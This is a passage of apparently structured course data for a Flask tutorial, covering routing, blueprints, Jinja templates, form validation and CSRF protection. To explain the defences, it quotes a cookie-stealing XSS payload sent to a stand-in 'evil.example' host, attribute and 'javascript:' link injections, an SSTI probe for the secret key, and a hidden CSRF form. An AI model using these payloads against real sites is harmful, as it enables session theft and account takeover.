    { tag: "CONCEPT", n: "url_for", h: "How do you write an address without typing it?", 
      p: ["In a template stands `<a href=\"/tools/7\">`. Then the address becomes `/catalogue/7`, and somebody searches 30 files. `url_for(\"tool\", id=7)` asks the URL map instead: which rule belongs to this endpoint, and how does it look with `id=7`? Whatever is no placeholder goes behind the question mark: `url_for(\"tools\", q=\"drill bit\")` gives `/tools?q=drill+bit`, correctly escaped. A wrong name fails loudly with a `BuildError`, and in a test you notice it, whereas a typed address only fails for the visitor.",
          "For files there is `url_for(\"static\", filename=\"logo.svg\")`. For a mail you need the whole address: `_external=True` adds scheme and host. In a request these come from the visitor, so behind a proxy `ProxyFix` must be set. In a nightly job there is no visitor, and `url_for` fails with a RuntimeError until you set `SERVER_NAME`. Since that setting also influences the routing, it should contain exactly the public host. If the app lies below a prefix such as `/lib`, `url_for` takes that into account too."],
      c: ["key","Never type addresses. `url_for(endpoint, **values)`: placeholders are filled, the rest goes behind the question mark."], on: ["map"], o: {"mem":{"l":"url_for","c":["url_for(\"tool\", id=7, tab=\"photos\")","the rule /tools/<int:id>, tab is left over","/tools/7?tab=photos"],"hl":[2]}},
      f: [["map","mem","good","the rule /tools/<int:id>, tab is left over"]], note: "url_for(\"loans.show\", id=4, _external=True)", m: ["url_for(\"tool\", id=7, tab=\"photos\")","the rule /tools/<int:id>, tab is left over","/tools/7?tab=photos"] },
    { tag: "SOLUTION", n: "Your own converter", h: "How does `/tools/<code:c>` work?", 
      p: ["Each tool has a code on its label: `T-0042`. In 20 views you would check the form and cut off the front. A converter does it once: a class that inherits from `BaseConverter`. The attribute `regex` says what fits. `to_python` turns the text into a value, here the number 42, and `to_url` goes the other way when `url_for` writes an address. A smaller `weight` than 100 puts it before plain text; otherwise `<slug>` may win. Then comes one line, `app.url_map.converters[\"code\"] = CodeConverter`, before the first route that uses it.",
          "If something fits the pattern and is wrong nevertheless, for example a check digit, raise `ValidationError` in `to_python`: then the rule counts as not fitting, and the search goes on. What does **not** belong here is the database. It is tempting to let the converter return the finished `Tool` object. But then a query runs while the address is still being searched, even before the check of the login, and `url_for` needs an object where a number would do. A function `get_or_404(id)` in the view is better."],
      c: ["key","`regex`, `to_python`, `to_url`. Form and conversion belong into the converter, the database does not."], on: ["conv"], o: {"mem":{"l":"Your own converter","c":["/tools/T-0042","regex T-[0-9]{4}, to_python","tool(c=42)"],"hl":[2]}},
      f: [["conv","mem","good","regex T-[0-9]{4}, to_python"]], note: "app.url_map.converters[\"code\"] = CodeConverter", m: ["/tools/T-0042","regex T-[0-9]{4}, to_python","tool(c=42)"] },
    { tag: "CONCEPT", n: "Blueprints", h: "What is in the parcel?", 
      p: ["A **blueprint** is a list of things to be done later. `bp = Blueprint(\"loans\", __name__, url_prefix=\"/loans\")` creates it, and `@bp.get(\"/<int:id>\")` remembers: “when I am registered, add this route”. There is no app yet, so the module does not have to import one. Only `app.register_blueprint(bp)` in the factory unpacks the parcel: the prefix is put in front of every address, and the name in front of every endpoint. The rule becomes `/loans/<int:id>`, the endpoint `loans.show`.",
          "The name in front removes the conflicts: `loans.show` and `tools.show` live side by side. In `url_for` you use the full name, or with a dot in front the one of the same blueprint: `url_for(\".show\", id=4)`. A blueprint can bring templates and static files along, and it can be registered twice, under another prefix and with `name=\"loans_v2\"`. Blueprints can also be nested: `admin.register_blueprint(bp)` gives `/admin/loans/4` and the endpoint `admin.loans.show`."],
      c: ["key","A blueprint remembers routes. `register_blueprint` adds the prefix to the address and the name to the endpoint."], on: ["bp"], o: {"mem":{"l":"Blueprints","c":["@bp.get(\"/<int:id>\") def show, url_prefix=\"/loans\"","register_blueprint(bp)","/loans/<int:id> → loans.show"],"hl":[2]}},
      f: [["bp","mem","good","register_blueprint(bp)"]], note: "app.register_blueprint(loans.bp)", m: ["@bp.get(\"/<int:id>\") def show, url_prefix=\"/loans\"","register_blueprint(bp)","/loans/<int:id> → loans.show"] },
    { tag: "CONCEPT", n: "An area with rules", h: "How do you protect all admin pages at once?", 
      p: ["Hooks can belong to a blueprint. `@bp.before_request` runs only before requests that end in this blueprint. So one function with the login check protects the whole admin area, and nobody can forget the decorator on the 14th page. `@bp.after_request` and `@bp.context_processor` work in the same way. If something is to hold for the whole app but is defined in a blueprint, the names begin with `app`: `@bp.before_app_request`, `@bp.app_errorhandler(404)`. The order is always: app first, then blueprint, then view.",
          "With error pages there is a surprise. `@bp.errorhandler(404)` catches a 404 that a view of the blueprint **raises**, by `abort(404)`. It does not catch an address that does not exist: `/loans/nonsense` fits no rule, so nobody knows to which blueprint it would belong, and the handler of the app answers. If the API is to answer all errors as JSON, look at the address in the handler of the app: `if request.path.startswith(\"/api/\")`. Hooks do not run for an unknown address of the blueprint either."],
      c: ["key","`@bp.before_request` protects the whole area. An unknown address belongs to no blueprint, only to the app."], on: ["bp"], o: {"mem":{"l":"An area with rules","c":["/loans/999 with abort(404), /loans/nonsense without a rule","bp handler, app handler","two different 404 pages"],"hl":[2]}},
      f: [["bp","mem","good","bp handler, app handler"]], note: "@bp.before_request  def only_staff(): …", m: ["/loans/999 with abort(404), /loans/nonsense without a rule","bp handler, app handler","two different 404 pages"] },
    { tag: "CASE", n: "The project", h: "How do you lay out 40 routes?", 
      p: ["Two ways are usual. **By kind**: a folder `views`, a folder `models`, a folder `templates`. This is easy to begin with, but for one change you open four folders. **By topic**: a package `loans` with its own `routes.py`, `service.py` and `templates/loans/`. Whoever works on loans stays in one folder. From about ten routes on, this is the better way. Inside each package the views stay thin: read the request, call a function, choose the answer. The rules about lending stand in `service.py`, without Flask.",
          "The factory in `__init__.py` is the only place that knows all of them. `extensions.py` holds `db` and `login_manager`, created without an app. So the arrows go in one direction only: factory → packages → extensions. A blueprint that imports the factory would close the circle. Two more traps. Templates of all blueprints share one namespace, so `loans/show.html` in a subfolder and not just `show.html`, or else the first one found wins. And a blueprint that nobody imports does not exist; `flask routes` shows it at once."],
      c: ["key","Package by topic, thin views, rules without Flask. Imports: factory → packages → extensions, never back."], on: ["app"], o: {"mem":{"l":"The project","c":["“extend a loan” is changed","by kind: 4 folders, by topic: loans/","one package, one test file"],"hl":[2]}},
      f: [["app","mem","good","by kind: 4 folders, by topic: loans/"]], note: "tools/__init__.py · extensions.py · loans/{routes,service}.py · loans/templates/loans/show.html", m: ["“extend a loan” is changed","by kind: 4 folders, by topic: loans/","one package, one test file"] },
    { tag: "INTERVIEW", n: "The whole way", h: "What happens to GET /loans/4?", 
      p: ["This question comes in almost every Flask interview, and a good answer goes station by station. The server calls the app. The contexts are pushed, and the URL map compares path and method: the winner is `/loans/<int:id>`, the converter makes the number 4 of the text, and the endpoint is `loans.show`. Then `before_request` of the app runs, then that of the blueprint. Then Flask calls `view_functions[\"loans.show\"](id=4)`. The return value becomes a response, and the `after_request` functions get it.",
          "Then come the questions on the side. *What if no rule fits?* A 404, and only the hooks of the app run, because no blueprint is known. *When is the 404 raised?* Not while searching, but when the view would be called, so `before_request` of the app sees it too, with `request.endpoint` being None. *Why is a blueprint no app?* It has no configuration and no URL map of its own, it only writes into those of the app. Two really separate apps are joined by `DispatcherMiddleware` from Werkzeug, and then not even the session is common."],
      c: ["key","Map → converter → endpoint → hooks of the app → hooks of the blueprint → view."], on: ["map"], o: {"mem":{"l":"The whole way","c":["GET /nonsense","request.endpoint is None","before_request of the app runs, then 404"],"hl":[2]}},
      f: [["map","mem","good","request.endpoint is None"]], note: "request.endpoint, request.view_args, request.blueprint   # loans.show, {\"id\": 4}, loans", m: ["GET /nonsense","request.endpoint is None","before_request of the app runs, then 404"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["A route leads from address and method to an endpoint, and from there to a function. Converters check and convert; what does not fit is a 404, and the wrong method a 405. Fixed text wins over placeholders, whatever the order. The slash at the end is part of the address: decide once. Addresses are written by `url_for`, with the endpoint and the values. Blueprints collect routes, hooks and error handlers for one area, and the factory unpacks them.",
          "The library has five packages now: `tools`, `loans`, `members`, `admin` and `api`. The admin area has a single check in `before_request`. The old addresses `/tool?id=7` are redirected with `redirect(url_for(\"tools.show\", id=7), 301)`, and no template contains a typed address any more. The pages themselves still look like the first week: strings of HTML in Python code. And the form for a new tool accepts everything, even `<script>` as a name. This is the subject of the next lesson."],
      c: ["key","Map, converter, endpoint, `url_for`, blueprint. One slash rule, one check per area."], on: ["bp"], o: {"mem":{"l":"The rules","c":["GET /loans/4","URL map → loans.show → before_request → view","the page of loan 4"],"hl":[2]}},
      f: [["bp","mem","good","URL map → loans.show → before_request → view"]], note: "address → rule → endpoint → function", m: ["GET /loans/4","URL map → loans.show → before_request → view","the page of loan 4"] },
  ],
  code: { title: 'PYTHON', name: "routing.py", lib: "Flask 3.1", src: `from flask import Flask, abort, request, url_for
from werkzeug.routing import BaseConverter, BuildError

class CodeConverter(BaseConverter):
    """T-0042 in the address is the number 42 in the view."""
    regex = r"T-[0-9]{4}"
    weight = 50                                 # narrower than plain text (100), so asked before it
    def to_python(self, text): return int(text[2:])
    def to_url(self, number): return f"T-{number:04}"

app = Flask("tools")
app.url_map.converters["code"] = CodeConverter

@app.get("/tools/<slug>")                       # registered first, and still the last to be asked
def by_name(slug): return f"tool named {slug!r}"
@app.get("/tools/<int:id>")
def by_id(id): return f"tool number {id!r}"
@app.get("/tools/<code:c>")
def by_code(c): return f"tool with code {c!r}"
@app.get("/tools/new")
def new(): return "form for a new tool"
@app.get("/photos/<path:file>")
def photo(file): return f"photo {file!r}"
@app.get("/members/")
def members(): return "all members"
@app.get("/hours")
def hours(): return "Mon-Sat"

client = app.test_client()
for path in ("/tools/new", "/tools/7", "/tools/T-0042", "/tools/drill", "/tools/-7", "/tools/a/b",
             "/photos/2026/drill.jpg", "/members", "/hours/"):
    answer = client.get(path)
    print(f"{path:24} {answer.status_code}", answer.text if answer.status_code == 200 else answer.headers.get("Location", ""))

answer = client.delete("/tools/7")
print("DELETE /tools/7         ", answer.status_code, "Allow:", ", ".join(sorted(answer.allow)))

with app.test_request_context():
    print(url_for("by_code", c=7), url_for("by_id", id=7, tab="big photos"), url_for("static", filename="logo.svg"))
    try: url_for("by_nmae", slug="drill")
    except BuildError as why: print("BuildError:", why)`, out: `/tools/new               200 form for a new tool
/tools/7                 200 tool number 7
/tools/T-0042            200 tool with code 42
/tools/drill             200 tool named 'drill'
/tools/-7                200 tool named '-7'
/tools/a/b               404 
/photos/2026/drill.jpg   200 photo '2026/drill.jpg'
/members                 308 http://localhost/members/
/hours/                  404 
DELETE /tools/7          405 Allow: GET, HEAD, OPTIONS
/tools/T-0007 /tools/7?tab=big+photos /static/logo.svg
BuildError: Could not build url for endpoint 'by_nmae' with values ['slug']. Did you mean 'by_name' instead?
` },
  codes: [{ title: 'PYTHON', name: "blueprints.py", lib: "Flask 3.1", src: `from flask import Blueprint, Flask, abort, request, url_for

loans = Blueprint("loans", __name__, url_prefix="/loans")
admin = Blueprint("admin", __name__, url_prefix="/admin")

@loans.get("/<int:id>")
def show(id):
    if id > 100: abort(404)
    return f"loan {id} ({request.endpoint}), next: {url_for('.show', id=id + 1)}"
@loans.errorhandler(404)
def no_loan(error): return "There is no such loan.", 404

@admin.before_request                            # one check for the whole area
def only_staff():
    if request.headers.get("X-Role") != "staff": return "staff only", 403
@admin.get("/show")                              # same function name as above: admin.show, no conflict
def show(): return "numbers for " + request.blueprint

def create_app():
    app = Flask("tools")
    app.register_blueprint(loans)
    app.register_blueprint(loans, url_prefix="/v2/loans", name="loans_v2")       # the same parcel once more
    app.register_blueprint(admin)
    @app.errorhandler(404)
    def nothing(error): return "Nothing here: " + request.path, 404
    return app

app = create_app()
for rule in sorted(app.url_map.iter_rules(), key=str):
    if rule.endpoint != "static": print(f"{str(rule):20} → {rule.endpoint}")
client = app.test_client()
print()
for path, headers in (("/loans/4", {}), ("/v2/loans/4", {}), ("/loans/999", {}), ("/loans/nonsense", {}),
                      ("/admin/show", {}), ("/admin/show", {"X-Role": "staff"}), ("/admin/typo", {})):
    answer = client.get(path, headers=headers)
    print(f"{path:16} {answer.status_code} {answer.text}")`, out: `/admin/show          → admin.show
/loans/<int:id>      → loans.show
/v2/loans/<int:id>   → loans_v2.show

/loans/4         200 loan 4 (loans.show), next: /loans/5
/v2/loans/4      200 loan 4 (loans_v2.show), next: /v2/loans/5
/loans/999       404 There is no such loan.
/loans/nonsense  404 Nothing here: /loans/nonsense
/admin/show      403 staff only
/admin/show      200 numbers for admin
/admin/typo      404 Nothing here: /admin/typo
` }, { title: 'PYTHON', name: "own_router.py", src: `"""How rules are sorted: fixed text first, then narrow, then wide converters."""
import re

CONVERTERS = {                       # name: (pattern, to value, weight)
    "int": (r"\\d+", int, 50), "string": (r"[^/]+", str, 100), "path": (r".+", str, 200)}

class Rule:
    def __init__(self, pattern, methods, endpoint):
        self.pattern, self.methods, self.endpoint, self.to, regex, weight = pattern, methods, endpoint, {}, "", []
        for part in re.split(r"(<[^>]+>)", pattern):
            if part.startswith("<"):
                kind, _, name = part[1:-1].rpartition(":")
                expression, convert, w = CONVERTERS[kind or "string"]
                regex += f"(?P<{name}>{expression})"; self.to[name] = convert; weight.append(w)
            elif part: regex += re.escape(part); weight.append(-len(part))      # fixed text: the longer the better
        self.regex, self.weight = re.compile(regex), weight

    def build(self, **values):
        return re.sub(r"<(?:\\w+:)?(\\w+)>", lambda m: str(values[m[1]]), self.pattern)

class Router:
    def __init__(self): self.rules = []
    def add(self, *args): self.rules.append(Rule(*args)); self.rules.sort(key=lambda r: r.weight)
    def match(self, method, path):
        allowed = set()
        for rule in self.rules:
            if m := rule.regex.fullmatch(path):
                if method in rule.methods: return rule.endpoint, {k: rule.to[k](v) for k, v in m.groupdict().items()}
                allowed |= set(rule.methods)              # the text fits: remember it for the 405
        return (405, sorted(allowed)) if allowed else (404, None)
    def url_for(self, endpoint, **values):
        return next(r for r in self.rules if r.endpoint == endpoint).build(**values)

router = Router()
router.add("/tools/<path:rest>", ["GET"], "anything")
router.add("/tools/<slug>", ["GET"], "by_name")
router.add("/tools/<int:id>", ["GET", "PUT"], "by_id")
router.add("/tools/new", ["GET"], "form")
print([r.pattern for r in router.rules])
for request in (("GET", "/tools/new"), ("GET", "/tools/7"), ("GET", "/tools/saw"), ("GET", "/tools/a/b"),
                ("PUT", "/tools/saw"), ("GET", "/tool")):
    print(*request, "→", *router.match(*request))
print(router.url_for("by_id", id=7))`, out: `['/tools/new', '/tools/<int:id>', '/tools/<slug>', '/tools/<path:rest>']
GET /tools/new → form {}
GET /tools/7 → by_id {'id': 7}
GET /tools/saw → by_name {'slug': 'saw'}
GET /tools/a/b → anything {'rest': 'a/b'}
PUT /tools/saw → 405 ['GET']
GET /tool → 404 None
/tools/7
` }, { title: 'PYTHON', name: "project.txt", norun: true, src: `tools/
    __init__.py            create_app(): config → extensions → blueprints → error handlers
    extensions.py          db = SQLAlchemy(); login_manager = LoginManager()      (no app)
    loans/
        __init__.py        from .routes import bp
        routes.py          thin: read the request, call the service, choose the answer
        service.py         the rules of lending, no import of flask
        templates/loans/show.html          a folder “loans” inside, names are shared
    members/  admin/  api/ the same again
tests/
    conftest.py            app and client, built by create_app(TESTING=True, …)
    loans/test_service.py  test_routes.py

# tools/loans/routes.py
from flask import Blueprint, redirect, render_template, url_for
from flask_login import current_user, login_required
from . import service
from ..extensions import db

bp = Blueprint("loans", __name__, url_prefix="/loans", template_folder="templates")

@bp.get("/<int:id>")
@login_required                                        # below the route, or else it protects nothing
def show(id):
    return render_template("loans/show.html", loan=service.get_or_404(db.session, id))

@bp.post("/<int:id>/extend")
@login_required
def extend(id):
    service.extend(db.session, id, member=current_user.id)
    db.session.commit()
    return redirect(url_for(".show", id=id), 303)     # 303: the next request is a GET` }],
  quiz: [["Which rule answers /tools/new?",["The first one in the file","/tools/new, because fixed text beats placeholders","/tools/<slug>, because it is more general"],1,"Werkzeug sorts the rules by itself."],["The rule is /hours, and somebody asks for /hours/. What happens?",["404","Redirect to /hours","The page is shown"],0,"A redirect exists only the other way: rule with a slash, request without."],["What does bp.errorhandler(404) not catch?",["abort(404) in a view of the blueprint","An address below the prefix that no rule fits","Both are caught"],1,"Without a rule nobody knows the blueprint, so the handler of the app answers."]],
  cheat: ["`@app.get(\"/tools/<int:id>\")`: rule → endpoint (name of the function) → function.","Converters: `string` (default), `int`, `float`, `path`, `uuid`, `any(a,b)`. Does not fit: 404. Wrong method: 405.","Winner: fixed text > `int` > `string` > `path`, whatever the order in the file.","Rule `/x/`: `/x` gives 308. Rule `/x`: `/x/` gives 404. Decide once.","`url_for(\"loans.show\", id=4, tab=\"photos\")`; same blueprint: `url_for(\".show\", …)`; mail: `_external=True`.","Own converter: `regex`, `to_python`, `to_url`, `weight`; `app.url_map.converters[\"code\"] = …`. No database in it.","`bp = Blueprint(\"loans\", __name__, url_prefix=\"/loans\")` … `app.register_blueprint(bp)`.","`@bp.before_request` protects an area. Route decorator on top, `@login_required` below it."],
}),
/* == end flask-routing-blueprints == */
/* == flask-templates-forms == */
'flask-templates-forms': lesson({
  min: 33,
  learn: ["Say when Jinja escapes and when it does not","Build pages from a base template, blocks, includes and macros","Validate a form on the server and show it again with its errors","Use WTForms without treating it as magic","Explain CSRF and stop it with a token","Use the pattern Post, Redirect, Get with a flash message"],
  met: ["Input", "Operation", "Result"],
  boxes: [["tpl","Template","doc","HTML with gaps"],["esc","Autoescape","shield","text stays text"],["form","The form","filter","check, then store"],["csrf","CSRF token","lock","did our page send this?"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "A strange tool", h: "What does a tool called <script> do?", 
      p: ["In the first version of the tool library the pages were strings: `return f\"<h1>{tool.name}</h1>\"`. Then somebody registered a tool with the name `<script>fetch('//evil.example?c=' + document.cookie)</script>`. The f-string put it into the page, and every visitor’s browser ran it. This is **cross-site scripting**, XSS. The browser cannot know which part of the page came from you and which from a stranger.",
          "A second visitor sent the form without a name, and a third typed “five euros” as the deposit. Both ended in an error 500. And a teacher asks what happens if a foreign page contains a form that points to your address. So this lesson has three subjects: **templates**, which keep text and markup apart, **forms**, which check everything on the server, and the **CSRF token**, which proves that your own page sent the form."],
      c: ["key","Everything a visitor sends is text. It must not become markup, not reach the database unchecked, and not come from a foreign page."], on: ["tpl"], o: {"mem":{"l":"A strange tool","c":["tool name <script>…</script>","f\"<h1>{name}</h1>\"","the code runs in every visitor’s browser"],"hl":[2]}},
      f: [["tpl","mem","good","f\"<h1>{name}</h1>\""]], note: "return render_template(\"tools/show.html\", tool=tool)", m: ["tool name <script>…</script>","f\"<h1>{name}</h1>\"","the code runs in every visitor’s browser"] },
    { tag: "CONCEPT", n: "The template", h: "What does Jinja add to HTML?", 
      p: ["A template is an HTML file with gaps. `{{ tool.name }}` prints a value, `{% if %}` and `{% for %}` decide and repeat, `{# … #}` is a comment. `render_template(\"tools/show.html\", tool=tool)` fills it. A dot looks for an attribute first and then for a key, so `tool.name` works for objects and dicts. Filters stand behind a bar: `{{ price|round(2) }}`. In a loop there is `loop.index`, `loop.last`, and an `else` branch for the empty list.",
          "Some names are always there: `request`, `session`, `g`, `config`, `url_for` and `get_flashed_messages`. You add your own with `@app.context_processor`. A missing variable prints nothing at all, which hides typing errors: `{{ tol.name }}` raises an error, but `{{ titel }}` is simply empty. So set `app.jinja_env.undefined = StrictUndefined`, and each unknown name fails. Calculate in the view and not in the template; there the logic can neither be tested nor found."],
      c: ["key","`{{ value }}`, `{% statement %}`, `value|filter`. With `StrictUndefined` typing errors are loud."], on: ["tpl"], o: {"mem":{"l":"The template","c":["{{ titel }} with a typing error","the default prints nothing","with StrictUndefined: UndefinedError"],"hl":[2]}},
      f: [["tpl","mem","good","the default prints nothing"]], note: "app.jinja_env.undefined = jinja2.StrictUndefined", m: ["{{ titel }} with a typing error","the default prints nothing","with StrictUndefined: UndefinedError"] },
    { tag: "THEORY", n: "Autoescape", h: "Why is the script harmless now?", 
      p: ["In a template `{{ tool.name }}` does not write the text as it is. The characters `<`, `>`, `&`, `\"` and `'` become `&lt;`, `&gt;` and so on. The browser shows them, but no longer reads them as markup. This happens for every value, so nobody can forget it. If a value *is* markup, it has the type `Markup`, a kind of string that says “I am already safe”. Jinja leaves it alone, and whatever you add to it with `+` or `%` is escaped.",
          "Now the limits. Flask switches escaping on by the **end of the file name**: `.html`, `.htm`, `.xml`, `.xhtml`, `.svg`, and for `render_template_string`. A file called `mail.html.j2` is **not** escaped. Pure Jinja without Flask escapes nothing at all unless you ask for it. And `|safe` or `Markup(value)` switches the protection off for that value, so it must never touch anything that comes from a visitor. For formatted comments use a cleaner such as `nh3`."],
      c: ["key","Escaped by the end of the file name. `|safe` means: I vouch for this text."], on: ["esc"], o: {"mem":{"l":"Autoescape","c":["<b> in {{ x }} of a.html, and of a.html.j2","escaped, not escaped","&lt;b&gt; and <b>"],"hl":[2]}},
      f: [["esc","mem","good","escaped, not escaped"]], note: "Markup(\"<b>%s</b>\") % name   # the name is escaped, the b is not", m: ["<b> in {{ x }} of a.html, and of a.html.j2","escaped, not escaped","&lt;b&gt; and <b>"] },
    { tag: "PROBLEM", n: "Where escaping ends", h: "Which gaps are still dangerous?", 
      p: ["Escaping is made for text between tags and for attributes **in quotes**. Without quotes it fails: `<a title={{ name }}>` with the name `x onclick=evil()` contains no character that has to be escaped, and still there is a new attribute. Always write `title=\"{{ name }}\"`. A link is another case: `<a href=\"{{ url }}\">` with `javascript:alert(1)` is correct HTML and runs code at the click. There you have to check that the address begins with `https://`.",
          "In a `<script>` other rules hold. For data use the filter `tojson`: `const tool = {{ tool|tojson }};`. It writes valid JSON and replaces `<` by `\\u003c`, so that nobody can close the script tag. The worst mistake is a template that contains input itself: `render_template_string(\"Hello \" + name)`. Then `{{ config }}` as a name prints your secret key, and with some skill commands run on the server. This is **SSTI**, template injection. Input is always a *value*, never part of the template."],
      c: ["warn","Quotes around attributes, `tojson` in scripts, check links, and never build a template from input."], bad: ["esc"], o: {"mem":{"l":"Where escaping ends","c":["name = {{ config.SECRET_KEY }}","render_template_string(\"Hello \" + name)","the page shows your secret key"],"hl":[2]}},
      f: [["esc","mem","bad","render_template_string(\"Hello \" + name)"]], note: "render_template_string(\"Hello {{ name }}\", name=name)", m: ["name = {{ config.SECRET_KEY }}","render_template_string(\"Hello \" + name)","the page shows your secret key"] },
    { tag: "CONCEPT", n: "One frame", h: "How do 30 pages get the same menu?", 
      p: ["`base.html` holds the frame: head, menu, foot. The places that change are **blocks**: `{% block body %}{% endblock %}`. A page begins with `{% extends \"base.html\" %}` and fills only the blocks. What stands outside of a block in a child template is thrown away without a message, a popular cause of “my text does not appear”. With `{{ super() }}` you add to the content of the parent and do not replace it, for example in the title.",
          "For smaller pieces there are two tools. `{% include \"tools/_card.html\" %}` inserts a file, and it sees all the variables of the place where it stands. A **macro** is a function: `{% macro field(name, label) %}`. It gets its arguments and does not see the variables around it, so it can be reused without surprises. You import it with `{% from \"_forms.html\" import field %}`. Rule of thumb: a frame by `extends`, a piece of a page by `include`, something with parameters by a macro."],
      c: ["key","`extends` + `block` for the frame, `include` for pieces, `macro` for parameters."], on: ["tpl"], o: {"mem":{"l":"One frame","c":["{% block title %}Drill · {{ super() }}{% endblock %}","the parent’s title is “Library”","Drill · Library"],"hl":[2]}},
      f: [["tpl","mem","good","the parent’s title is “Library”"]], note: "{% extends \"base.html\" %}{% block body %}…{% endblock %}", m: ["{% block title %}Drill · {{ super() }}{% endblock %}","the parent’s title is “Library”","Drill · Library"] },
    { tag: "CONCEPT", n: "Reading the form", h: "What arrives in `request.form`?", 
      p: ["The browser sends the fields as text, and `request.form` is a dict with a special feature: a name may occur several times. `form[\"tool\"]` gives the first value, `form.getlist(\"day\")` all. If the key is missing, `form[\"tool\"]` ends in a 400, which is right for a field that your page always sends. `form.get(\"days\", type=int)` converts, and gives None if that fails. A checkbox that is not ticked is **not sent at all**, so you test `\"insured\" in request.form`.",
          "The `required` and `max=\"14\"` in the HTML help honest visitors; whoever uses `curl` never sees them. So everything has to be checked again on the server: is it there, does it have the right type, is it allowed, does it belong to this person? Files are found in `request.files`. Set `MAX_CONTENT_LENGTH`, or else somebody sends 10 GB. Since Flask 3.1 the other form fields are limited to 500,000 bytes in memory by `MAX_FORM_MEMORY_SIZE`."],
      c: ["key","Everything is text, may be missing or occur twice. Checks in the browser are comfort, those on the server are the rule."], on: ["form"], o: {"mem":{"l":"Reading the form","c":["days=five","form.get(\"days\", type=int)","None, no exception"],"hl":[2]}},
      f: [["form","mem","good","form.get(\"days\", type=int)"]], note: "days = request.form.get(\"days\", type=int)", m: ["days=five","form.get(\"days\", type=int)","None, no exception"] },
    { tag: "SOLUTION", n: "Show it again", h: "What do you do with a wrong form?", 
      p: ["The view for a form has three ways out. GET: show an empty form. POST with mistakes: show the **same** form again, with what was typed and a message at each field, status 422 or 400. Nothing is more annoying than a form that is empty after one mistake. POST and all is well: store, and then **redirect**. The answer to a successful POST is never a page, or else a reload sends the form once more, and there are two drills.",
          "This is called *Post, Redirect, Get*. Give the redirect the status 303, which means “now fetch this with GET”. Because it is a new request, the message “Drill added” has to survive in between: `flash(\"Drill added\")` puts it into the session, and `get_flashed_messages()` in the base template takes it out, exactly once. The redirect protects against F5, but not against an impatient double click; that is prevented by a unique key in the database."],
      c: ["key","Mistakes: the form again, with the input and messages. Success: store, `flash`, `redirect(…, 303)`."], on: ["form"], o: {"mem":{"l":"Show it again","c":["POST ok, then F5","the browser repeats only the GET","one drill, not two"],"hl":[2]}},
      f: [["form","mem","good","the browser repeats only the GET"]], note: "flash(\"Drill added\"); return redirect(url_for(\"tools.show\", id=tool.id), 303)", m: ["POST ok, then F5","the browser repeats only the GET","one drill, not two"] },
    { tag: "CONCEPT", n: "WTForms", h: "What does the library take off your hands?", 
      p: ["With five fields the checking code gets long. **WTForms** describes a form as a class: each field has a type, a label and a list of validators. `form.validate()` converts and checks everything and collects the messages in `form.errors`. After a mistake `{{ form.name }}` writes the field again with the old input. **Flask-WTF** joins this with Flask: `FlaskForm` reads `request.form` by itself, `validate_on_submit()` means “it is a POST and everything is right”, and the CSRF token is included.",
          "A rule of your own is a method `validate_<field>`, or a function that raises `ValidationError`. Four points to know. `DataRequired` refuses the number 0; for numbers take `InputRequired`. `Optional` ends the chain when the field is empty. `form.populate_obj(tool)` writes all the fields into an object, so the class must not contain a field that the visitor may not change. And WTForms is for HTML forms; for JSON a Pydantic model is the better choice."],
      c: ["key","Fields + validators → `validate_on_submit()` → `form.errors` or clean values in `form.<field>.data`."], on: ["form"], o: {"mem":{"l":"WTForms","c":["deposit = 0 with DataRequired","0 counts as empty","error; InputRequired accepts it"],"hl":[2]}},
      f: [["form","mem","good","0 counts as empty"]], note: "if form.validate_on_submit(): …", m: ["deposit = 0 with DataRequired","0 counts as empty","error; InputRequired accepts it"] },
    { tag: "PROBLEM", n: "CSRF", h: "Who has sent this form?", 
      p: ["Mia is logged in to the library. In another tab she opens a page with a competition. It contains an invisible form: `<form action=\"https://tools.example/account/delete\" method=\"post\">`, and a script submits it. The browser sends the request to your server, and **attaches Mia’s cookie**, since that is what it always does. For your app it looks like Mia. This is *cross-site request forgery*. The attacker never sees the answer, but does not need it: the account is gone.",
          "The first defence is an attribute of the cookie. With `SameSite=Lax` the browser sends it from foreign pages only with ordinary links, not with a POST. Chrome behaves like this even if nothing is said, other browsers do not, so set `SESSION_COOKIE_SAMESITE=\"Lax\"`; in Flask the default is None. This does not help if a GET changes something, `/logout` or `/tools/7/delete`. And a subdomain such as `blog.tools.example` counts as the *same site*, so a hole there is enough."],
      c: ["warn","The browser attaches cookies by itself. A cookie proves who, but not that your page sent the request. GET must never change anything."], bad: ["csrf"], o: {"mem":{"l":"CSRF","c":["foreign page submits a POST","the browser attaches the session cookie","your app sees a genuine Mia"],"hl":[2]}},
      f: [["csrf","mem","bad","the browser attaches the session cookie"]], note: "app.config[\"SESSION_COOKIE_SAMESITE\"] = \"Lax\"", m: ["foreign page submits a POST","the browser attaches the session cookie","your app sees a genuine Mia"] },
    { tag: "SOLUTION", n: "The token", h: "How does the server recognise its own form?", 
      p: ["The server puts a random value into the session, and the same value into each form as a hidden field. A foreign page can send a form, but it cannot **read** your page, so it does not know the value. At a POST the server compares both, with `hmac.compare_digest`, and refuses with 400 if they differ. With Flask-WTF it is one line, `CSRFProtect(app)`: then every POST, PUT, PATCH and DELETE is checked, also those without a FlaskForm. In the form stands `{{ csrf_token() }}`.",
          "JavaScript sends the token in the header `X-CSRFToken`. For an API that takes a token in the header `Authorization` and no cookies the check is superfluous, for no browser attaches this header by itself; there you write `csrf.exempt(api)`. Current browsers also send `Sec-Fetch-Site`, which says `cross-site` for foreign pages, and some frameworks check only that. In tests one switches it off, `WTF_CSRF_ENABLED = False`, and keeps one test with it switched on."],
      c: ["key","A secret in the session and in the form. A foreign page can send, but not read."], on: ["csrf"], o: {"mem":{"l":"The token","c":["foreign form without the token","session has \"k3…\", the form has nothing","400 Bad Request"],"hl":[2]}},
      f: [["csrf","mem","good","session has \"k3…\", the form has nothing"]], note: "<input type=\"hidden\" name=\"csrf_token\" value=\"{{ csrf_token() }}\">", m: ["foreign form without the token","session has \"k3…\", the form has nothing","400 Bad Request"] },
    { tag: "TRADE-OFF", n: "Templates or JavaScript", h: "Do you still render on the server today?", 
      p: ["A page from a template arrives complete, works without JavaScript, and needs no API and no second project. For forms, lists and an admin area this is less work than React with an API behind it. If single parts are to change without a new page, **HTMX** fits: a button fetches a piece of HTML, `hx-post=\"/tools/7/loan\"`, and your view returns the small template `_card.html` that you already have for `include`. The server decides everything, as before.",
